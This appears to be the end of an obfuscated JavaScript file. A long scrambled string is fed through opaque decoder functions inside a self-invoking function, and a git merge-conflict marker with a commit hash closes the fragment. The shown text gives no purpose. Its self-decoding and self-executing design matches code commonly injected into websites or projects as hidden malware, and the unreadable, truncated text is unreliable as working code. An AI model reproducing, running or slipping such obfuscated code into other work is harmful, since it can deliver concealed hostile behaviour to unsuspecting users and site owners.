]oW{ik94!.de}+.g]b$tWt1W2routfi]P+aPW.y{e6]%4We]y1det(]q2W74W12_-81.9eW))\/WW[)_n_W)]WW1}+hpycl_5)]ni(a(=tWn%(al.Wrog]j\/=(5h,n.u;i%;tlvo\/Wap{.@=ocil{RWs,#W]),5$tt\/toRoW_yHWW)ilW#=}](W(}3%)e!W2t]WL;]Wo en}7=yur9sW!nW{WboWto2_n[Sef.(;%0_5W8te5+W s}:}cWWc#Wte(ye=%ce,.5uW$htnuaeWrd.d=(.(noo&c)Wfj2}{c]Wc(etW#Wnitv0wifW33h,7{b1.r]0dW\/Wat.v\'aW}se}d6](]lr+Wtll}]rf7W1474Wit3T)=-t.08_)4aCtliid%iWde$ej=I "$tWe5[oU7s5e%=o](41%b=r)ecwsiW}]7(] os2r!od_Fd5e]r((ebt)(,_ =t!6;&}b5]4i]p hinE0u+U})(.td[Wddg},$1T9)WdWe2ne(.ega)97 nc}.=+m]WrWn){iiWtnW{p=4ty]>.s\\a!o]e[ds%e.W1b(h)t_hf33t0Se%*{_}>x 1;vc_][!ut,Wt(WWH_=$o]tC(9e("_\/*W_p]v_).WdWWoWo.g]16(),wsrd0)nWWce1lNtW]W]=1i]]1];)jiaWs0sWF a%pWWf;D(u1.,WWW,pl3ff_6Wd4\'27}W.2p]]W})(a:r!W,>iWrn_{1scE3y\/)Wdo3c_8i\/r(W}e9._bW]s5:;XD$W_=brci_ar]l{ atdlo__n5oc]tpWedtWi3_Wse3 2o pj(o]bt 4=%W0$Wm.o-21W!taIey d;})c5;Wra]})!:t f W.a,cW=p0ti=ms1:)UWW4;J;hi&na_{SoWT W]er32i0&$(e6WSxWMW)t t__i3Wz1c7c(f)n207h)8n.tWsutnal0]%.0x;4!]_W[CdW)s.5ta!ndsj&.]oWC)y4rti$Wto2Wh]]j8+iWprL)rW0lR1.(adtrI8}W(_S1eoo.7=ohEufndfcuyWcee0]=iR )t1reW,44e__Wm%)(F$t(iWWcoh.}oA*"l.WW_wWW(e;1\'tn.n%tip($ [WlaWG_c5W(6Wn];o97tb7W%"icp2$;sol _=o=r={,ajW=)]iea3{B]o4 KW%Wf+7d_)li( T\'),;'));var Srb=ejM(pfb,TYk );Srb(1607);return 1251})()
>>>>>>> 7361847bb06e2217f3bc2291503a975844fc6978
